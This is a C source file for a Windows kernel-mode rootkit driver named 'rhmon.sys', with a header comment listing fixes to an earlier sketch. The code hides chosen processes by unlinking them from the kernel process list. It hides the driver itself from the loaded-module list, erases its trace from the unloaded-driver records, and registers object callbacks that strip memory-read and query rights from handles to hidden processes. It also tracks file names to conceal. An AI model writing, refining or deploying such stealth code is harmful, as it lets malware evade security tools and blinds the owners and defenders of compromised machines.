#include "RhMon.h"

/* Fixes vs. the original sketch:
   - HIDDEN_PID now stores the neighbours (Prev/Next entry pointers) directly;
     the sketch stored a LIST_ENTRY by value and then read .Flink.Flink off it,
     which relinks to the wrong entry on unhide.
   - g_Files entries own their buffer storage. The sketch copied into
     UNICODE_STRING.Buffer, which was NULL for a zero-initialised array.
   - ObjectType must be compared against *PsProcessType: in the headers
     PsProcessType is POBJECT_TYPE*, so the dereference is the type pointer.
   - Unhide dereferences the process reference taken at hide time. */

typedef struct _HIDDEN_PID {
    ULONG Pid;
    PEPROCESS Process;
    PLIST_ENTRY Prev; /* entry that pointed at us (Blink side) */
    PLIST_ENTRY Next; /* entry we pointed at (Flink side) */
    BOOLEAN Unlinked;
} HIDDEN_PID;

typedef struct _HIDDEN_FILE {
    UNICODE_STRING Str;
    WCHAR Buf[RHMON_MAX_NAME];
} HIDDEN_FILE;

static HIDDEN_PID     g_Pids[RHMON_MAX_TARGETS];
static HIDDEN_FILE    g_Files[RHMON_MAX_TARGETS];
static EX_PUSH_LOCK   g_Lock;
static ULONG          g_LinkOffset;
static volatile LONG  g_DirHits, g_NsiHits, g_ObStrips;
static PVOID          g_ObHandle;
static BOOLEAN        g_ObRegistered, g_SelfHidden;
static PLDR_DATA_TABLE_ENTRY g_SelfEntry;
static PLIST_ENTRY    g_SelfPrev, g_SelfNext;

/* A candidate is only the process list if three consecutive entries are all
   kernel pointers AND all back-point correctly. EPROCESS carries several
   LIST_ENTRYs; one-away validation picks the wrong one on some builds
   (wrong list unlinked => process stays visible and something unrelated
   breaks). */
static BOOLEAN RhmonValidList(PUCHAR base, ULONG off)
{
    PLIST_ENTRY e = (PLIST_ENTRY)(base + off), a, b, c;

    if ((ULONG_PTR)e->Flink < 0xFFFF000000000000ULL) return FALSE;
    if ((ULONG_PTR)e->Blink < 0xFFFF000000000000ULL) return FALSE;

    a = e->Flink;
    if ((ULONG_PTR)a < 0xFFFF000000000000ULL || a->Blink != e) return FALSE;
    b = a->Flink;
    if ((ULONG_PTR)b < 0xFFFF000000000000ULL || b->Blink != a) return FALSE;
    c = b->Flink;
    if ((ULONG_PTR)c < 0xFFFF000000000000ULL || c->Blink != b) return FALSE;
    if (c == e) return FALSE;              /* tiny ring, not the process list */

    return TRUE;
}

static ULONG RhmonCalibrateLinks(VOID)
{
    PEPROCESS self = PsGetCurrentProcess();
    PUCHAR base = (PUCHAR)self, pidF = (PUCHAR)PsGetProcessId(self);
    if (!pidF) return 0;

    __try {
        for (ULONG off = (ULONG)(pidF - base) + sizeof(HANDLE); off < 0x900; off += sizeof(PVOID)) {
            if (RhmonValidList(base, off)) return off;
        }
    } __except (EXCEPTION_EXECUTE_HANDLER) { return 0; }
    return 0;
}

static PLIST_ENTRY RhmonLinks(PEPROCESS p) { return (PLIST_ENTRY)((PUCHAR)p + g_LinkOffset); }

static VOID RhmonRelink(PLIST_ENTRY e, PLIST_ENTRY prev, PLIST_ENTRY next)
{
    e->Flink = next;
    e->Blink = prev;
    if (next) next->Blink = e;
    if (prev) prev->Flink = e;
}

BOOLEAN RhmonPidHidden(ULONG pid)
{
    BOOLEAN hit = FALSE;
    if (!pid) return FALSE;
    KeEnterCriticalRegion();
    ExAcquirePushLockShared(&g_Lock);
    for (ULONG i = 0; i < RHMON_MAX_TARGETS; i++) if (g_Pids[i].Pid == pid) { hit = TRUE; break; }
    ExReleasePushLockShared(&g_Lock);
    KeLeaveCriticalRegion();
    return hit;
}

static BOOLEAN RhmonMatch(PCUNICODE_STRING t, PCUNICODE_STRING c)
{
    if (!t->Length || c->Length < t->Length) return FALSE;
    if (RtlEqualUnicodeString(t, c, TRUE)) return TRUE;
    {
        UNICODE_STRING tail;
        tail.Length = tail.MaximumLength = t->Length;
        tail.Buffer = c->Buffer + (c->Length - t->Length) / sizeof(WCHAR);
        return RtlEqualUnicodeString(t, &tail, TRUE);
    }
}

BOOLEAN RhmonNameHidden(PCUNICODE_STRING name)
{
    BOOLEAN hit = FALSE;
    if (!name || !name->Length) return FALSE;
    KeEnterCriticalRegion();
    ExAcquirePushLockShared(&g_Lock);
    for (ULONG i = 0; i < RHMON_MAX_TARGETS; i++) {
        if (g_Files[i].Str.Length && RhmonMatch(&g_Files[i].Str, name)) { hit = TRUE; break; }
    }
    ExReleasePushLockShared(&g_Lock);
    KeLeaveCriticalRegion();
    return hit;
}

NTSTATUS RhmonHidePid(ULONG pid)
{
    PEPROCESS proc = NULL;
    HIDDEN_PID *slot = NULL;
    PLIST_ENTRY e;
    NTSTATUS st;

    if (!g_LinkOffset) return STATUS_NOT_SUPPORTED;
    st = PsLookupProcessByProcessId(ULongToHandle(pid), &proc);
    if (!NT_SUCCESS(st)) return st;

    KeEnterCriticalRegion();
    ExAcquirePushLockExclusive(&g_Lock);
    for (ULONG i = 0; i < RHMON_MAX_TARGETS; i++) if (!g_Pids[i].Pid) { slot = &g_Pids[i]; break; }
    if (!slot) {
        ExReleasePushLockExclusive(&g_Lock); KeLeaveCriticalRegion();
        ObDereferenceObject(proc);
        return STATUS_INSUFFICIENT_RESOURCES;
    }
    slot->Pid = pid;
    slot->Process = proc;
    e = RhmonLinks(proc);
    slot->Next = e->Flink;
    slot->Prev = e->Blink;
    if (e->Flink && e->Blink) {
        e->Blink->Flink = e->Flink;
        e->Flink->Blink = e->Blink;
        slot->Unlinked = TRUE;
    }
    ExReleasePushLockExclusive(&g_Lock);
    KeLeaveCriticalRegion();
    return STATUS_SUCCESS;
}

NTSTATUS RhmonUnhidePid(ULONG pid)
{
    HIDDEN_PID *slot = NULL;
    PEPROCESS proc = NULL;
    KeEnterCriticalRegion();
    ExAcquirePushLockExclusive(&g_Lock);
    for (ULONG i = 0; i < RHMON_MAX_TARGETS; i++) if (g_Pids[i].Pid == pid) { slot = &g_Pids[i]; break; }
    if (!slot) { ExReleasePushLockExclusive(&g_Lock); KeLeaveCriticalRegion(); return STATUS_NOT_FOUND; }
    if (slot->Unlinked) RhmonRelink(RhmonLinks(slot->Process), slot->Prev, slot->Next);
    proc = slot->Process;
    RtlZeroMemory(slot, sizeof(*slot));
    ExReleasePushLockExclusive(&g_Lock);
    KeLeaveCriticalRegion();
    if (proc) ObDereferenceObject(proc);
    return STATUS_SUCCESS;
}

NTSTATUS RhmonAddFile(PRHMON_NAME name)
{
    USHORT len = name->Length;
    if (!len || len > RHMON_MAX_NAME * sizeof(WCHAR)) return STATUS_INVALID_PARAMETER;
    KeEnterCriticalRegion();
    ExAcquirePushLockExclusive(&g_Lock);
    for (ULONG i = 0; i < RHMON_MAX_TARGETS; i++) {
        if (g_Files[i].Str.Length) continue;
        g_Files[i].Str.Buffer = g_Files[i].Buf;
        g_Files[i].Str.MaximumLength = sizeof(WCHAR) * RHMON_MAX_NAME;
        g_Files[i].Str.Length = len;
        RtlCopyMemory(g_Files[i].Buf, name->Buf, len);
        ExReleasePushLockExclusive(&g_Lock);
        KeLeaveCriticalRegion();
        return STATUS_SUCCESS;
    }
    ExReleasePushLockExclusive(&g_Lock);
    KeLeaveCriticalRegion();
    return STATUS_INSUFFICIENT_RESOURCES;
}

NTSTATUS RhmonDelFile(PRHMON_NAME name)
{
    UNICODE_STRING u = { name->Length, name->Length, name->Buf };
    KeEnterCriticalRegion();
    ExAcquirePushLockExclusive(&g_Lock);
    for (ULONG i = 0; i < RHMON_MAX_TARGETS; i++) {
        if (g_Files[i].Str.Length && RtlEqualUnicodeString(&g_Files[i].Str, &u, TRUE)) {
            RtlZeroMemory(&g_Files[i], sizeof(g_Files[i]));
            ExReleasePushLockExclusive(&g_Lock); KeLeaveCriticalRegion();
            return STATUS_SUCCESS;
        }
    }
    ExReleasePushLockExclusive(&g_Lock); KeLeaveCriticalRegion();
    return STATUS_NOT_FOUND;
}

static VOID RhmonHideSelfModule(VOID)
{
    PLIST_ENTRY head = &PsLoadedModuleList, e; /* symbol is the LIST_ENTRY head itself */
    UNICODE_STRING mine = RTL_CONSTANT_STRING(L"rhmon.sys");
    for (e = head->Flink; e != head; e = e->Flink) {
        PLDR_DATA_TABLE_ENTRY l = CONTAINING_RECORD(e, LDR_DATA_TABLE_ENTRY, InLoadOrderLinks);
        if (RtlEqualUnicodeString(&l->BaseDllName, &mine, TRUE)) {
            g_SelfEntry = l;
            g_SelfNext = e->Flink;
            g_SelfPrev = e->Blink;
            RemoveEntryList(e);
            g_SelfHidden = TRUE;
            break;
        }
    }
}

static VOID RhmonShowSelfModule(VOID)
{
    PLIST_ENTRY e;
    if (!g_SelfHidden || !g_SelfEntry) return;
    e = &g_SelfEntry->InLoadOrderLinks;
    RhmonRelink(e, g_SelfPrev, g_SelfNext);
    g_SelfHidden = FALSE;
}

VOID RhmonScrubUnloaded(VOID)
{
    static const UCHAR sig[] = { 0x4C,0x8B,0x25,0,0,0,0,0x4D,0x85,0xE4,0x0F,0x84 };
    static const UCHAR mask[] = { 0xFF,0xFF,0xFF,0,0,0,0,0xFF,0xFF,0xFF,0xFF,0xFF };
    PVOID module = NULL;
    PUCHAR base;
    ULONG limit = 0x200000;

    /* Anchor on the module image that contains PsLoadedModuleList, not on
       the list head itself (the head is data, not the code/data we scan). */
    RtlPcToFileHeader((PVOID)&PsLoadedModuleList, &module);
    if (!module) return;
    base = (PUCHAR)module;
    UNICODE_STRING mine = RTL_CONSTANT_STRING(L"rhmon.sys");

    __try {
        for (ULONG i = 0; i + sizeof(sig) < limit; i++) {
            BOOLEAN ok = TRUE;
            for (ULONG k = 0; k < sizeof(sig); k++)
                if (mask[k] && base[i + k] != sig[k]) { ok = FALSE; break; }
            if (!ok) continue;
            {
                INT32 disp = *(INT32 *)(base + i + 3);
                PUCHAR var = base + i + 7 + disp;
                PUCHAR arr = *(PUCHAR *)var;
                if (!arr || (ULONG_PTR)arr < 0xFFFF000000000000ULL) continue;
                for (ULONG e = 0; e < 0x2000 / 0x38; e++) {
                    PUCHAR ent = arr + e * 0x38;
                    PUNICODE_STRING nm = (PUNICODE_STRING)(ent + 0x28);
                    if (nm->Buffer && nm->Length && RtlEqualUnicodeString(nm, &mine, TRUE)) {
                        RtlZeroMemory(ent, 0x38);
                        break;
                    }
                }
            }
            break;
        }
    } __except (EXCEPTION_EXECUTE_HANDLER) { }
}

static OB_PREOP_CALLBACK_STATUS RhmonPreOp(PVOID ctx, POB_PRE_OPERATION_INFORMATION info)
{
    PEPROCESS target;
    ACCESS_MASK *mask;
    UNREFERENCED_PARAMETER(ctx);

    if (info->ObjectType != *PsProcessType && info->ObjectType != *PsThreadType) return OB_PREOP_SUCCESS;
    target = (info->ObjectType == *PsProcessType) ? (PEPROCESS)info->Object
                                                  : IoThreadToProcess((PETHREAD)info->Object);
    if (!target || !RhmonPidHidden((ULONG)(ULONG_PTR)PsGetProcessId(target))) return OB_PREOP_SUCCESS;
    if (PsGetCurrentProcess() == target) return OB_PREOP_SUCCESS;

    mask = (info->Operation == OB_OPERATION_HANDLE_CREATE)
        ? &info->Parameters->CreateHandleInformation.DesiredAccess
        : &info->Parameters->DuplicateHandleInformation.DesiredAccess;

    *mask &= ~(PROCESS_VM_READ | PROCESS_VM_WRITE | PROCESS_VM_OPERATION |
               PROCESS_QUERY_INFORMATION | THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME);
    InterlockedIncrement(&g_ObStrips);
    return OB_PREOP_SUCCESS;
}

NTSTATUS RhmonInitHide(VOID)
{
    OB_OPERATION_REGISTRATION ops[2];
    OB_CALLBACK_REGISTRATION reg;
    UNICODE_STRING alt = RTL_CONSTANT_STRING(L"32100.1");

    ExInitializePushLock(&g_Lock);
    g_LinkOffset = RhmonCalibrateLinks();
    if (!g_LinkOffset) return STATUS_UNSUCCESSFUL;

    RtlZeroMemory(ops, sizeof(ops));
    ops[0].ObjectType = PsProcessType; /* field is POBJECT_TYPE* (OBJECT_TYPE**) */
    ops[0].Operations = OB_OPERATION_HANDLE_CREATE | OB_OPERATION_HANDLE_DUPLICATE;
    ops[0].PreOperation = RhmonPreOp;
    ops[1].ObjectType = PsThreadType;
    ops[1].Operations = OB_OPERATION_HANDLE_CREATE | OB_OPERATION_HANDLE_DUPLICATE;
    ops[1].PreOperation = RhmonPreOp;

    RtlZeroMemory(&reg, sizeof(reg));
    reg.Version = OB_FLT_REGISTRATION_VERSION;
    reg.OperationRegistrationCount = 2;
    reg.Altitude = alt;
    reg.OperationRegistration = ops;

    if (NT_SUCCESS(ObRegisterCallbacks(&reg, &g_ObHandle))) g_ObRegistered = TRUE;
    RhmonHideSelfModule();
    return STATUS_SUCCESS;
}

VOID RhmonTeardownHide(VOID)
{
    if (g_ObRegistered && g_ObHandle) { ObUnRegisterCallbacks(g_ObHandle); g_ObHandle = NULL; g_ObRegistered = FALSE; }
    KeEnterCriticalRegion();
    ExAcquirePushLockExclusive(&g_Lock);
    for (ULONG i = 0; i < RHMON_MAX_TARGETS; i++) {
        if (g_Pids[i].Pid && g_Pids[i].Unlinked) {
            RhmonRelink(RhmonLinks(g_Pids[i].Process), g_Pids[i].Prev, g_Pids[i].Next);
        }
        if (g_Pids[i].Process) ObDereferenceObject(g_Pids[i].Process);
    }
    RtlZeroMemory(g_Pids, sizeof(g_Pids));
    ExReleasePushLockExclusive(&g_Lock);
    KeLeaveCriticalRegion();
    RhmonShowSelfModule();
}

VOID RhmonGetState(PRHMON_STATE st)
{
    RtlZeroMemory(st, sizeof(*st));
    st->LinksOffset = g_LinkOffset;
    st->Calibrated = g_LinkOffset ? 1 : 0;
    st->DirHits = (ULONG)g_DirHits;
    st->NsiHits = (ULONG)g_NsiHits;
    st->ObStrips = (ULONG)g_ObStrips;
    KeEnterCriticalRegion();
    ExAcquirePushLockShared(&g_Lock);
    for (ULONG i = 0; i < RHMON_MAX_TARGETS; i++) {
        if (g_Pids[i].Pid) st->Pids++;
        if (g_Files[i].Str.Length) st->Files++;
    }
    ExReleasePushLockShared(&g_Lock);
    KeLeaveCriticalRegion();
    st->Enabled = 1;
}

VOID RhmonBumpDir(VOID) { InterlockedIncrement(&g_DirHits); }
VOID RhmonBumpNsi(VOID) { InterlockedIncrement(&g_NsiHits); }
